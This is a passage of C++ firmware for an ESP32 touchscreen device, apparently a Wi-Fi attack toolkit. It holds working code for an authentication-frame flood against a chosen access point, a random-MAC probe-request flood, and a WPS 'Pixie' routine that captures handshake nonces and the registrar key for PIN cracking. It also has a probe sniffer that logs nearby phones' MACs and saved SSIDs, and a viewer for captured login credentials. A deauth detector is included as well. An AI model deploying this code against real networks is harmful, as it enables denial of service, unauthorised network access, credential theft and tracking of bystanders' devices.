  memcpy(e.src, f + 10, 6);
  e.ch = pkt->rx_ctrl.channel;
  e.kind = st;
  e.at = millis();
  gIdsTotal++;
  portEXIT_CRITICAL_ISR(&gReconMux);
}

void reconStart(wifi_promiscuous_filter_t filter, wifi_promiscuous_cb_t cb) {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(cb);
  esp_wifi_set_promiscuous(true);
}

void reconStop() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
}
}  // namespace

void probeSniff(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  portENTER_CRITICAL(&gReconMux);
  gProbeCount = 0;
  gProbeFrames = 0;
  memset(gProbes, 0, sizeof(gProbes));
  portEXIT_CRITICAL(&gReconMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  reconStart(flt, probeCb);

  uint32_t start = millis();
  uint32_t lastDraw = 0;
  uint8_t hop = 1;
  uint8_t hopMax = hopMaxChannel();
  const int top = 52;
  const int rowH = 22;
  const int rows = (H - top - FOOTER_H - 2) / rowH;
  int first = 0;

  while (digitalRead(0) == HIGH) {
    bool asleep = ssActive(ui);
    if (!asleep && ssJustWoke(ui)) {
      lastDraw = 0;
    }
    if (!asleep) {
      if (ui.exitRequested(false)) break;
      if (ui.touch().pressed()) {
        int tx = 0, ty = 0;
        bool hit = ui.touch().read(tx, ty);
        ui.waitRelease(400);
        int liveN;
        portENTER_CRITICAL(&gReconMux);
        liveN = gProbeCount;
        portEXIT_CRITICAL(&gReconMux);
        if (hit && rows > 0 && liveN > rows && tx > W - 30) {
          if (ty < H / 2) {
            if (first > 0) first--;
          } else if (first + rows < liveN) {
            first++;
          }
          lastDraw = 0;
          continue;
        }
        break;
      }
    }
    if (millis() - start > 150) {
      start = millis();
      hop = (hop >= hopMax) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }

    if (!asleep && millis() - lastDraw > 400) {
      lastDraw = millis();
      ProbeDev snap[40];
      int n;
      uint32_t frames;
      portENTER_CRITICAL(&gReconMux);
      n = gProbeCount;
      if (n > 40) n = 40;
      frames = gProbeFrames;
      memcpy(snap, gProbes, sizeof(ProbeDev) * n);
      portEXIT_CRITICAL(&gReconMux);

      t.fillScreen(C_BG);
      ui.header("PROBE SNIFF", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_GREEN, C_BG);
      char head[48];
      snprintf(head, sizeof(head), "%d devices  %lu probes", n,
               (unsigned long)frames);
      t.drawString(head, 10, 38, 1);

      if (first > n - rows) first = n - rows;
      if (first < 0) first = 0;
      for (int i = 0; i < rows && first + i < n; i++) {
        const ProbeDev &d = snap[first + i];
        int y = top + i * rowH;
        uint16_t bg = (i & 1) ? C_PANEL : C_BG;
        t.fillRect(0, y, W, rowH - 1, bg);
        char mac[20];
        snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                 d.mac[0], d.mac[1], d.mac[2], d.mac[3], d.mac[4], d.mac[5]);
        t.setTextColor(C_AMBER, bg);
        t.drawString(mac, 8, y + 6, 1);
        char ss[28];
        ui.textFit(d.ssid[0] ? d.ssid : "<wild>", ss, sizeof(ss), W - 176, 1);
        t.setTextColor(C_TEXT, bg);
        t.drawString(ss, 116, y + 6, 1);
        t.setTextDatum(TR_DATUM);
        t.setTextColor(d.rssi > -65 ? C_GOOD : (d.rssi > -80 ? C_AMBER : C_BAD),
                       bg);
        char rb[8];
        snprintf(rb, sizeof(rb), "%d", d.rssi);
        t.drawString(rb, W - 28, y + 6, 1);
        t.setTextDatum(TL_DATUM);
      }
      if (n > rows) {
        if (first > 0) {
          t.fillTriangle(W - 24, top + 9, W - 10, top + 9, W - 17,
                         top + 1, C_AMBER);
        }
        if (first + rows < n) {
          int by = top + (rows - 1) * rowH + 12;
          t.fillTriangle(W - 24, by, W - 10, by, W - 17, by + 8, C_AMBER);
        }
      }
      if (n == 0) {
        t.setTextColor(C_MUTED, C_BG);
        t.drawString("listening... phones probe constantly", 10, 70, 1);
      }
      t.setTextColor(C_MUTED, C_BG);
      char foot[48];
      if (n > rows) {
        int lastIdx = first + rows < n ? first + rows : n;
        snprintf(foot, sizeof(foot), "hop ch%d  %d-%d/%d", hop, first + 1,
                 lastIdx, n);
      } else {
        snprintf(foot, sizeof(foot), "hop ch%d", hop);
      }
      t.drawString(foot, 10, H - FOOTER_H - 12, 1);
      ui.footer(n > rows ? "EDGE=SCROLL  TAP / BOOT = BACK" : "TAP / BOOT = BACK");
    }
    delay(4);
  }

  reconStop();
  ui.waitRelease(400);
  waitBootRelease(1500);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
}

void channelMap(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  portENTER_CRITICAL(&gReconMux);
  for (int i = 0; i < 14; i++) gChFrames[i] = 0;
  portEXIT_CRITICAL(&gReconMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  reconStart(flt, chanCb);

  uint32_t hopAt = millis();
  uint32_t drawAt = 0;
  uint8_t hop = 1;
  uint8_t hopMax = hopMaxChannel();

  while (digitalRead(0) == HIGH) {
    bool asleep = ssActive(ui);
    if (!asleep && ssJustWoke(ui)) {
      drawAt = 0;
    }
    if (!asleep) {
      if (ui.exitRequested(true)) break;
      if (ui.touch().pressed()) {
        ui.waitRelease(400);
        break;
      }
    }
    if (millis() - hopAt > 130) {
      hopAt = millis();
      hop = (hop >= hopMax) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }

    if (!asleep && millis() - drawAt > 350) {
      drawAt = millis();
      uint32_t counts[14];
      uint32_t total = 0;
      portENTER_CRITICAL(&gReconMux);
      memcpy(counts, (const void *)gChFrames, sizeof(counts));
      portEXIT_CRITICAL(&gReconMux);
      for (int i = 1; i <= hopMax; i++) total += counts[i];

      t.fillScreen(C_BG);
      ui.header("CHANNEL MAP", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      char head[40];
      snprintf(head, sizeof(head), "frames %lu  ch%d", (unsigned long)total, hop);
      t.drawString(head, 10, 36, 1);

      uint32_t peak = 1;
      for (int i = 1; i <= hopMax; i++) if (counts[i] > peak) peak = counts[i];

      const int baseY = H - FOOTER_H - 22;
      const int maxH = baseY - 58;
      const int bw = 18;
      const int gap = (W - 20 - (int)hopMax * bw) / (hopMax > 1 ? hopMax - 1 : 1);
      for (int i = 1; i <= hopMax; i++) {
        int x = 10 + (i - 1) * (bw + gap);
        int h = (int)((counts[i] * (uint32_t)maxH) / peak);
        if (h < 1 && counts[i]) h = 1;
        t.fillRect(x, baseY - h, bw, h, i == hop ? C_AMBER : C_GREEN);
        t.setTextDatum(TC_DATUM);
        t.setTextColor(i == hop ? C_AMBER : C_MUTED, C_BG);
        char lb[4];
        snprintf(lb, sizeof(lb), "%d", i);
        t.drawString(lb, x + bw / 2, baseY + 3, 1);
      }
      t.drawFastHLine(8, baseY, W - 16, C_PANEL2);
      ui.footer("TAP / BOOT = BACK");
    }
    delay(3);
  }

  reconStop();
  ui.waitRelease(400);
  waitBootRelease(1500);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
}

void deauthIds(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  portENTER_CRITICAL(&gReconMux);
  gDeauthCount = 0;
  gDisassocCount = 0;
  gIdsTotal = 0;
  memset(gIds, 0, sizeof(gIds));
  portEXIT_CRITICAL(&gReconMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  reconStart(flt, idsCb);

  uint32_t hopAt = millis();
  uint32_t drawAt = 0;
  uint32_t lastTotal = 0;
  uint8_t hop = 1;
  uint8_t hopMax = hopMaxChannel();
  bool flash = false;

  while (digitalRead(0) == HIGH) {
    bool asleep = ssActive(ui);
    if (!asleep && ssJustWoke(ui)) {
      drawAt = 0;
    }
    if (!asleep) {
      if (ui.exitRequested(true)) break;
      if (ui.touch().pressed()) {
        ui.waitRelease(400);
        break;
      }
    }
    if (millis() - hopAt > 130) {
      hopAt = millis();
      hop = (hop >= hopMax) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }

    if (!asleep && millis() - drawAt > 300) {
      drawAt = millis();
      uint32_t de, dis;
      int total;
      IdsEvent ev[8];
      portENTER_CRITICAL(&gReconMux);
      de = gDeauthCount;
      dis = gDisassocCount;
      total = gIdsTotal;
      memcpy(ev, (const void *)gIds, sizeof(ev));
      portEXIT_CRITICAL(&gReconMux);

      if (total != (int)lastTotal) {
        flash = true;
        lastTotal = total;
      }

      t.fillScreen(C_BG);
      ui.header("DEAUTH IDS", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      char head[40];
      snprintf(head, sizeof(head), "listening  ch%d", hop);
      t.drawString(head, 10, 36, 1);

      t.setTextColor(flash ? C_BAD : C_GREEN, C_BG);
      char line[40];
      snprintf(line, sizeof(line), "DEAUTH     %lu", (unsigned long)de);
      t.drawString(line, 12, 54, 2);
      t.setTextColor(C_AMBER, C_BG);
      snprintf(line, sizeof(line), "DISASSOC   %lu", (unsigned long)dis);
      t.drawString(line, 12, 80, 2);

      int n = total < 8 ? total : 8;
      int top = 104;
      for (int k = 0; k < n; k++) {
        int idx = (total - 1 - k) % 8;
        if (idx < 0) idx += 8;
        IdsEvent &e = ev[idx];
        int y = top + k * 15;
        char lb[44];
        snprintf(lb, sizeof(lb), "%02X%02X>%02X%02X %s ch%u",
                 e.src[0], e.src[1], e.dst[0], e.dst[1],
                 e.kind == 12 ? "deauth" : "disas", e.ch);
        t.setTextColor(e.kind == 12 ? C_TEXT : C_MUTED, C_BG);
        t.drawString(lb, 10, y + 2, 1);
      }
      if (n == 0) {
        t.setTextColor(C_MUTED, C_BG);
        t.drawString("no deauth frames yet", 10, top + 2, 1);
      }
      flash = false;
      ui.footer("TAP / BOOT = BACK");
    }
    delay(3);
  }

  reconStop();
  ui.waitRelease(400);
  waitBootRelease(1500);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
}

void savedLogins(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  int page = 0;
  for (;;) {
    if (ssActive(ui)) continue;
    ssJustWoke(ui);
    Preferences p;
    p.begin("cydsavedLogins", false);
    String log = p.getString("log", "");
    p.end();

    t.fillScreen(C_BG);
    ui.header("SAVED CREDS", true);

    if (log.length() == 0) {
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("nothing captured yet", 12, 64, 2);
      t.setTextColor(C_TEXT, C_BG);
      t.drawString("portal + credential test save here", 12, 96, 1);
      ui.footer("BOOT = BACK");
      int x = 0, y = 0;
      if (!ui.waitTap(x, y, true)) {
        if (ui.screensaverJustWoke()) {
          ui.touch().clearLatch();
          continue;
        }
        return;
      }
      return;
    }

    static String lines[80];
    int total = 0;
    int end = log.length();
    while (end > 0 && total < 80) {
      int start = log.lastIndexOf('\n', end - 1);
      String line = log.substring(start + 1, end);
      if (line.length()) lines[total++] = line;
      if (start < 0) break;
      end = start;
    }
    const int perPage = 10;
    int pages = (total + perPage - 1) / perPage;
    if (page >= pages) page = pages - 1;
    if (page < 0) page = 0;
    int first = page * perPage;
    int n = total - first;
    if (n > perPage) n = perPage;

    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    char cnt[40];
    snprintf(cnt, sizeof(cnt), "%d saved  page %d/%d", total, page + 1, pages);
    t.drawString(cnt, 12, 38, 1);
    if (total > perPage) {
      t.setTextColor(C_GREEN, C_BG);
      if (page > 0) t.drawString("^", W - 18, 52, 2);
      if (page + 1 < pages) t.drawString("v", W - 18, 168, 2);
    }

    int y = 54;
    for (int r = 0; r < n; r++) {
      const String &ln = lines[first + r];
      String left, right;
      credParseLine(ln, left, right);

      char lbuf[40];
      char rbuf[44];
      ui.textFit(left.c_str(), lbuf, sizeof(lbuf), 104, 1);
      ui.textFit(right.c_str(), rbuf, sizeof(rbuf), W - 160, 1);
      bool newest = (page == 0 && r == 0);
      t.setTextColor(newest ? C_AMBER : C_TEXT, C_BG);
      t.drawString(lbuf, 12, y, 1);
      if (right.length()) {
        t.setTextColor(newest ? C_GOOD : C_MUTED, C_BG);
        t.drawString(rbuf, 124, y, 1);
      }
      y += 16;
    }

    ui.footer("TAP = CLEAR   GUTTER = PAGE");
    int x = 0, ytap = 0;
    if (!ui.waitTap(x, ytap, true)) {
      if (ui.screensaverJustWoke()) {
        ui.touch().clearLatch();
        continue;
      }
      return;
    }
    if (x >= W - 28 && total > perPage) {
      if (ytap < H / 2) { if (page > 0) page--; }
      else { if (page + 1 < pages) page++; }
      continue;
    }

    static const char *opts[] = {"KEEP", "CLEAR ALL"};
    int c = ui.menu("CLEAR LOG?", opts, 2, true);
    if (c == 1) {
      Preferences q;
      q.begin("cydsavedLogins", false);
      q.remove("log");
      q.end();
      ptCacheForgetHits();
      t.fillScreen(C_BG);
      ui.header("SAVED CREDS", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_GOOD, C_BG);
      t.drawString("cleared.", 12, 64, 2);
      uint32_t clearStart = millis();
      while ((uint32_t)(millis() - clearStart) < 700) {
        if (!ssActive(ui)) delay(10);
      }
    }
  }
}


// ---------------------------------------------------------------------------
// Frame load tests: authentication and probe-request bursts
// ---------------------------------------------------------------------------
namespace {
uint16_t gLoadSeq = 0;

void randomMac(uint8_t *m) {
  for (int i = 0; i < 6; i++) m[i] = (uint8_t)esp_random();
  m[0] = (m[0] & 0xFE) | 0x02;  // locally administered, unicast
}

bool sendAuthFrame(const uint8_t *ap) {
  uint8_t f[30] = {0};
  f[0] = 0xB0;  // authentication
  f[1] = 0x00;
  memcpy(f + 4, ap, 6);   // DA = AP; auth is a unicast exchange
  randomMac(f + 10);
  memcpy(f + 16, ap, 6);
  f[22] = gLoadSeq & 0xFF;
  f[23] = gLoadSeq >> 8;
  gLoadSeq += 0x10;
  f[24] = 0x00; f[25] = 0x00;  // open system
  f[26] = 0x01; f[27] = 0x00;  // transaction seq 1
  f[28] = 0x00; f[29] = 0x00;  // status 0
  return rawTx(f, sizeof(f));
}

bool sendProbeFrame(uint8_t ch) {
  uint8_t f[64] = {0};
  f[0] = 0x40;  // probe request
  f[1] = 0x00;
  memset(f + 4, 0xFF, 6);
  randomMac(f + 10);
  memset(f + 16, 0xFF, 6);
  f[22] = gLoadSeq & 0xFF;
  f[23] = gLoadSeq >> 8;
  gLoadSeq += 0x10;
  static const char cs[] =
      "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
  uint8_t sl = 4 + (uint8_t)(esp_random() % 9);
  f[24] = 0x00;               // SSID IE
  f[25] = sl;
  for (int i = 0; i < sl; i++) f[26 + i] = cs[esp_random() % (sizeof(cs) - 1)];
  uint8_t *p = f + 26 + sl;
  *p++ = 0x01; *p++ = 0x02;   // rates
  *p++ = 0x82; *p++ = 0x84;
  *p++ = 0x03; *p++ = 0x01; *p++ = ch;  // DS param
  return rawTx(f, (int)(p - f));
}
}  // namespace

void authLoad(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  Net nets[24];
  t.fillScreen(C_BG);
  ui.header("AUTH FLOOD", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("scanning...", 12, 48, 2);
  int n = scanNets(nets, 24, &ui);
  if (n < 0) return;
  if (n <= 0) {
    auto drawNone = [&]() {
      t.fillScreen(C_BG);
      ui.header("AUTH FLOOD", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("no networks", 12, 60, 2);
      ui.footer("BOOT = BACK");
    };
    drawNone();
    int x, y;
    ssWaitTapDraw(ui, x, y, true, drawNone);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }
  int sel = selectNetwork(ui, nets, n, "FLOOD TARGET");
  if (sel < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  uint8_t ap[6];
  memcpy(ap, nets[sel].bssid, 6);
  uint8_t ch = nets[sel].ch;
  String ssid = nets[sel].ssid;

  carrierAp();
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

  uint32_t sent = 0;
  uint32_t last = millis();
  uint32_t lastDraw = 0;
  uint32_t start = millis();

  bool stop = false;
  while (digitalRead(0) == HIGH && !stop) {
    bool asleep = ssActive(ui);
    if (!asleep && ssJustWoke(ui)) {
      t.fillScreen(C_BG);
      ui.header("AUTH FLOOD", true);
      lastDraw = 0;
    }
    if (!asleep) {
      if (ui.exitRequested(true)) break;
      if (ui.touch().pressed()) {
        ui.waitRelease(400);
        break;
      }
    }
    for (int i = 0; i < 40; i++) {
      if ((i & 7) == 0 && !asleep && ui.exitRequested(true)) {
        stop = true;
        break;
      }
      if (sendAuthFrame(ap)) sent++;
      if ((i & 7) == 7) yield();
    }
    if (!asleep && millis() - lastDraw > 250) {
      lastDraw = millis();
      t.fillRect(0, HEADER_H, W, H - HEADER_H - FOOTER_H, C_BG);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("TARGET", 12, 38, 1);
      t.setTextColor(C_TEXT, C_BG);
      char sb[40];
      ui.textFit(ssid.c_str(), sb, sizeof(sb), W - 24, 2);
      t.drawString(sb, 12, 50, 2);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("CHANNEL", 12, 76, 1);
      t.setTextColor(C_GREEN, C_BG);
      char cb[16];
      snprintf(cb, sizeof(cb), "%u", ch);
      t.drawString(cb, 12, 88, 2);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("AUTH FRAMES", 12, 116, 1);
      t.setTextColor(C_AMBER, C_BG);
      char fb[32];
      snprintf(fb, sizeof(fb), "%lu", (unsigned long)sent);
      t.drawString(fb, 12, 128, 3);
      uint32_t secs = (millis() - start) / 1000;
      t.setTextColor(C_MUTED, C_BG);
      snprintf(fb, sizeof(fb), "%lu/s  %lus", (unsigned long)(sent / (secs ? secs : 1)),
               (unsigned long)secs);
      t.drawString(fb, 12, 160, 1);
      ui.footer("TAP / BOOT = STOP");
    }
    delay(1);
  }
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  (void)last;
  waitBootRelease(1500);
}

void probeLoad(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  carrierAp();
  esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);

  uint32_t sent = 0;
  uint32_t lastDraw = 0;
  uint32_t start = millis();
  uint8_t hop = 6;
  uint8_t hopMax = hopMaxChannel();
  uint32_t hopAt = millis();

  bool stop = false;
  while (digitalRead(0) == HIGH && !stop) {
    bool asleep = ssActive(ui);
    if (!asleep && ssJustWoke(ui)) {
      lastDraw = 0;
    }
    if (!asleep) {
      if (ui.exitRequested(true)) break;
      if (ui.touch().pressed()) {
        ui.waitRelease(400);
        break;
      }
    }
    for (int i = 0; i < 30; i++) {
      if ((i & 7) == 0 && !asleep && ui.exitRequested(true)) {
        stop = true;
        break;
      }
      if (sendProbeFrame(hop)) sent++;
      if ((i & 7) == 7) yield();
    }
    if (millis() - hopAt > 200) {
      hopAt = millis();
      hop = (hop >= hopMax) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }
    if (!asleep && millis() - lastDraw > 250) {
      lastDraw = millis();
      t.fillScreen(C_BG);
      ui.header("PROBE FLOOD", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("PROBE REQUESTS", 12, 44, 1);
      t.setTextColor(C_AMBER, C_BG);
      char fb[32];
      snprintf(fb, sizeof(fb), "%lu", (unsigned long)sent);
      t.drawString(fb, 12, 56, 3);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("CHANNEL", 12, 100, 1);
      t.setTextColor(C_GREEN, C_BG);
      snprintf(fb, sizeof(fb), "%u", hop);
      t.drawString(fb, 12, 112, 2);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("random MAC + random SSID", 12, 150, 1);
      ui.footer("TAP / BOOT = STOP");
    }
    delay(1);
  }
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  (void)start;
  waitBootRelease(1500);
}

// ---------------------------------------------------------------------------
// WPS Pixie: enrollee handshake capture (M1-M8 + registrar public key)
// ---------------------------------------------------------------------------
namespace {
portMUX_TYPE gPixieMux = portMUX_INITIALIZER_UNLOCKED;

struct PixieData {
  volatile uint32_t frames;
  volatile uint8_t seen;      // bit (msg-1) for M1..M8
  volatile uint8_t lastMsg;
  volatile int pkLen;
  volatile int authLen;
  volatile int enLen;
  volatile int rnLen;
  uint8_t pk[192];
  uint8_t auth[8];
  uint8_t en[16];
  uint8_t rn[16];
};
PixieData gPixie;

IRAM_ATTR void pixieTake(uint16_t id, const uint8_t *val, int len) {
  if (id == 0x103C && len > 0) {                 // registrar public key
    int c = len > 192 ? 192 : len;
    memcpy(gPixie.pk, val, c);
    gPixie.pkLen = c;
  } else if (id == 0x1005 && len > 0) {          // auth type
    int c = len > 8 ? 8 : len;
    memcpy(gPixie.auth, val, c);
    gPixie.authLen = c;
  } else if (id == 0x101A && len == 16) {        // enrollee nonce
    memcpy(gPixie.en, val, 16);
    gPixie.enLen = 16;
  } else if (id == 0x101B && len == 16) {        // registrar nonce
    memcpy(gPixie.rn, val, 16);
    gPixie.rnLen = 16;
  }
}

void IRAM_ATTR pixieCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 36) return;
  if ((f[0] & 0x0C) != 0x08) return;             // data
  int hdr = 24;
  if (f[0] & 0x80) hdr += 2;                     // QoS
  if (len < hdr + 20) return;
  const uint8_t *llc = f + hdr;
  if (llc[0] != 0xAA || llc[1] != 0xAA || llc[6] != 0x88 || llc[7] != 0x8E)
    return;
  const uint8_t *eap = llc + 8;
  if (eap[1] != 0) return;                       // EAPOL type 0: EAP packet
  const uint8_t *wsc = eap + 4;                  // EAP header
  if (wsc[4] != 0xFE || wsc[5] != 0x00 || wsc[6] != 0x37 || wsc[7] != 0x2A)
    return;                                      // EAP expanded WSC vendor id
  const uint8_t *tlv = wsc + 12;
  int end = hdr + 8 + 4 + (int)((eap[2] << 8) | eap[3]);
  if (end > len) end = len;

  portENTER_CRITICAL_ISR(&gPixieMux);
  gPixie.frames++;
  int pos = (int)(tlv - f);
  uint8_t msg = 0;
  while (pos + 4 <= end) {
    uint16_t id = ((uint16_t)f[pos] << 8) | f[pos + 1];
    int alen = ((int)f[pos + 2] << 8) | f[pos + 3];
    const uint8_t *val = f + pos + 4;
    if (pos + 4 + alen > end) break;
    if (id == 0x1022 && alen >= 1) msg = val[0];
    else pixieTake((uint16_t)id, val, alen);
    pos += 4 + alen;
  }
  if (msg >= 4 && msg <= 11) {
    gPixie.seen |= (1u << (msg - 4));
    gPixie.lastMsg = msg;
  }
  portEXIT_CRITICAL_ISR(&gPixieMux);
}
}  // namespace

void wpsPixie(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();
  uint8_t hopMax = hopMaxChannel();

  // Reuse the WPS scan collector.
  portENTER_CRITICAL(&gWpsMux);
  gWpsFound = 0;
  memset(gWps, 0, sizeof(gWps));
  portEXIT_CRITICAL(&gWpsMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(120);

  auto drawScanBase = [&]() {
    t.fillScreen(C_BG);
    ui.header("WPS CAPTURE", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("scanning for WPS...", 12, 48, 1);
  };
  drawScanBase();

  wifi_promiscuous_filter_t flt;
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(wpsSniffer);
  esp_wifi_set_promiscuous(true);
  uint32_t start = millis();
  uint32_t wakeGuard = 0;
  bool scanCancelled = false;
  while (millis() - start < 9000) {
    bool asleep = ssActive(ui);
    if (!asleep && ui.screensaverJustWoke()) {
      ui.touch().clearLatch();
      wakeGuard = millis() + 250;   // swallow the wake tap
      drawScanBase();
    }
    if ((int32_t)(wakeGuard - millis()) <= 0) {
      if (digitalRead(0) == LOW || ui.exitRequested(false)) {
        scanCancelled = true;
        break;
      }
      int tx0 = 0, ty0 = 0;
      if (ui.touch().read(tx0, ty0)) {
        ui.waitRelease(400);
        ui.touch().clearLatch();
        scanCancelled = true;
        break;
      }
    }
    int ch = 1 + ((millis() - start) / 500) % hopMax;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    delay(40);
  }
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  waitBootRelease(1500);
  if (scanCancelled) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  while (ssActive(ui)) delay(10);
  ssJustWoke(ui);

  WpsAp results[24];
  int count;
  portENTER_CRITICAL(&gWpsMux);
  count = gWpsFound;
  memcpy(results, gWps, sizeof(WpsAp) * count);
  portEXIT_CRITICAL(&gWpsMux);

  if (count == 0) {
    auto drawNone = [&]() {
      t.fillScreen(C_BG);
      ui.header("WPS CAPTURE", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("No WPS APs found.", 12, 60, 2);
      ui.footer("BOOT = BACK");
    };
    drawNone();
    int x, y;
    ssWaitTapDraw(ui, x, y, true, drawNone);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  const char *labels[24];
  int pick[24];
  int named = 0;
  for (int i = 0; i < count; i++) {
    if (!results[i].ssid[0]) continue;
    labels[named] = results[i].ssid;
    pick[named] = i;
    named++;
  }
  if (named == 0) {
    auto drawNoNamed = [&]() {
      t.fillScreen(C_BG);
      ui.header("WPS CAPTURE", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("No named WPS APs.", 12, 60, 2);
      ui.footer("BOOT = BACK");
    };
    drawNoNamed();
    int x, y;
    ssWaitTapDraw(ui, x, y, true, drawNoNamed);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }
  int sel = ui.menu("PIXIE TARGET", labels, named, true);
  if (sel < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  int choice = pick[sel];
  uint8_t ch = results[choice].ch;
  String ssid = labels[sel];
  uint8_t bssid[6];
  memcpy(bssid, results[choice].bssid, 6);

  portENTER_CRITICAL(&gPixieMux);
  memset(&gPixie, 0, sizeof(gPixie));
  portEXIT_CRITICAL(&gPixieMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

  esp_wps_config_t cfg = WPS_CONFIG_INIT_DEFAULT(WPS_TYPE_PIN);
  bool wpsOk = (esp_wifi_wps_enable(&cfg) == ESP_OK);
  esp_err_t st = wpsOk ? esp_wifi_wps_start(0) : ESP_FAIL;
  if (!wpsOk || st != ESP_OK) {
    if (wpsOk) esp_wifi_wps_disable();
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    auto drawStartFail = [&]() {
      t.fillScreen(C_BG);
      ui.header("WPS CAPTURE", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("WPS start failed.", 12, 60, 2);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("tap or BOOT to return", 12, 90, 1);
      ui.footer("TAP / BOOT = BACK");
    };
    drawStartFail();
    int fx, fy;
    ssWaitTapDraw(ui, fx, fy, true, drawStartFail);
    ui.waitRelease(400);
    return;
  }

  delay(60);
  wifi_promiscuous_filter_t df;
  df.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&df);
  esp_wifi_set_promiscuous_rx_cb(pixieCb);
  esp_wifi_set_promiscuous(true);

  uint32_t began = millis();
  uint32_t lastDraw = 0;
  wakeGuard = 0;
  ui.screensaverReset();
  while (digitalRead(0) == HIGH) {
    bool asleep = ssActive(ui);
    if (!asleep) {
      if (ui.screensaverJustWoke()) {
        ui.touch().clearLatch();
        wakeGuard = millis() + 250;   // swallow the wake tap
        lastDraw = 0;
      }
      if ((int32_t)(wakeGuard - millis()) <= 0) {
